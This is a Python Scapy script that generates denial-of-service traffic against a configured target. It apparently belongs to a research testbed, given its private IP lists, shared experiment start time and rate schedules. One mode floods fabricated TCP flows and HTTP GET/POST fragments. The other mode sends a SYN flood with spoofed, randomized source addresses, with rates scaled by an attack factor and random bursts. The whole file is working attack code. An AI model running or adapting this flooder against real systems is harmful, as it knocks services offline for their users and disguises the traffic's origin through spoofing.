from scapy.all import *
import argparse
import json
import random
import subprocess
import time
import math
import config
import pickle
from ipaddress import ip_network

random.seed(43)

# shouldnt use config file
TARGET_IP = config.TARGET_IP
TARGET_PORT = config.TARGET_PORT
INTERVAL = config.INTERVAL
TOTAL_DURATION = config.TOTAL_DURATION
ATTACK_SCALE = config.ATTACK_SCALE

FLOWS_PER_IP_RANGE = (100, 200)
START_PORT = 40_000
PAYLOAD_SIZE_RANGE = (16, 1400)
TOTAL_STEPS_RANGE = (4, 101)
SEND_BATCH_SIZE = 100

parser = argparse.ArgumentParser()
parser.add_argument("--source-ip", help="Local IPv4 address to send from")
parser.add_argument("--start-time", type=float, help="Shared experiment start (Unix timestamp)")
parser.add_argument(
    "--attack-mode", choices=("flow", "syn"), default="flow",
    help="flow: existing flow traffic; syn: randomized source IP/port SYN flood",
)
args = parser.parse_args()
source_ip = args.source_ip
if args.attack_mode == "syn" and source_ip not in config.SYN_SOURCE_NETWORK_BY_IP:
    parser.error("SYN mode requires --source-ip from config.PRIVATE_IP_LIST")

print(
    f"Sending {args.attack_mode} traffic from {source_ip} to {TARGET_IP}:{TARGET_PORT}",
    flush=True,
)

path = "/tmp/ip_" + str(source_ip) + "_attack_scheduler.pkl"

with open(path, "rb") as file:
    profile = pickle.load(file)["values"]

profile = [x * ATTACK_SCALE for x in profile]

def flow_packets():
    # IPごとに異なるパターンを、同じseedで再現できるようにする。
    rng = random.Random(f"43:{source_ip}")
    while True:
        flows_per_ip = rng.randint(*FLOWS_PER_IP_RANGE)
        flows = []
        for _ in range(flows_per_ip):
            mode = rng.choice(("tcp", "get", "post", "chunked_http"))
            body = b"X" * rng.randint(*PAYLOAD_SIZE_RANGE)
            host = f"Host: {TARGET_IP}\r\n".encode()
            if mode in ("get", "chunked_http"):
                payload = (f"GET /test/{rng.randrange(1000)} HTTP/1.1\r\n".encode()
                           + host + b"Connection: keep-alive\r\n\r\n")
            elif mode == "post":
                payload = (b"POST /test HTTP/1.1\r\n" + host
                           + f"Content-Length: {len(body)}\r\n".encode()
                           + b"Connection: keep-alive\r\n\r\n" + body)
            else:
                payload = body
            # 小さいHTTP断片も混ぜる。実際のHTTP接続・応答処理は行わない。
            chunk_size = rng.randint(8, 32) if mode == "chunked_http" else 1400
            flows.append((rng.randint(*TOTAL_STEPS_RANGE), payload, chunk_size))

        sent_bytes = [0] * flows_per_ip
        for step in range(max(steps for steps, _, _ in flows)):
            for flow_id, (total_steps, data, chunk_size) in enumerate(flows):
                if step >= total_steps:
                    continue
                client_isn = (100000 + flow_id * 1009) % (2**32)
                server_isn = (200000 + flow_id * 7919) % (2**32)
                ack = (server_isn + 1) % (2**32)
                seq = (client_isn + 1 + sent_bytes[flow_id]) % (2**32)
                payload = b""

                if step == 0:
                    flags, seq, ack = "S", client_isn, 0
                elif step == 1:
                    flags, seq = "A", (client_isn + 1) % (2**32)
                elif step == total_steps - 1:
                    flags = "FA"
                else:
                    flags = "PA"
                    offset = sent_bytes[flow_id] % len(data)
                    payload = data[offset:offset + chunk_size]
                    sent_bytes[flow_id] += len(payload)

                yield (
                    IP(src=source_ip, dst=TARGET_IP)
                    / TCP(
                        sport=START_PORT + flow_id,
                        dport=TARGET_PORT,
                        flags=flags,
                        seq=seq,
                        ack=ack,
                    )
                    / Raw(load=payload)
                )


def syn_packets():
    # Keep the logical AS identifiable while randomizing each packet's source.
    network = ip_network(config.SYN_SOURCE_NETWORK_BY_IP[source_ip])
    rng = random.Random(f"43:syn:{source_ip}")
    while True:
        yield (
            IP(
                src=str(network.network_address + rng.randrange(1, network.num_addresses - 1)),
                dst=TARGET_IP,
            )
            / TCP(
                sport=rng.randint(1024, 65535),
                dport=TARGET_PORT,
                flags="S",
                seq=rng.getrandbits(32),
                ack=0,
            )
        )


packets = syn_packets() if args.attack_mode == "syn" else flow_packets()
start_time = args.start_time if args.start_time is not None else time.time()
time.sleep(max(0.0, start_time - time.time()))

while time.time() - start_time < TOTAL_DURATION:

    elapsed = time.time() - start_time

    idx = int(elapsed // INTERVAL) % len(profile)
    next_idx = (idx + 1) % len(profile)

    progress = (elapsed % INTERVAL) / INTERVAL

    base_rate = (
        profile[idx] * (1 - progress)
        + profile[next_idx] * progress
    )

    micro_wave = 0.2 * math.sin(2 * math.pi * elapsed / 5)
    noise = random.uniform(-0.15, 0.15)

    rate = base_rate * (1 + micro_wave + noise)

    if random.random() < 0.1:
        rate *= random.uniform(2, 5)

    rate = max(1, int(rate))

    for offset in range(0, rate, SEND_BATCH_SIZE):
        if time.time() - start_time >= TOTAL_DURATION:
            break
        batch_size = min(SEND_BATCH_SIZE, rate - offset)
        send([next(packets) for _ in range(batch_size)], verbose=False)

    # print(
    #     f"{elapsed:6.1f}s | "
    #     f"phase={idx} -> {next_idx} | "
    #     f"pps={rate}"
    # )

    time.sleep(0.0001)
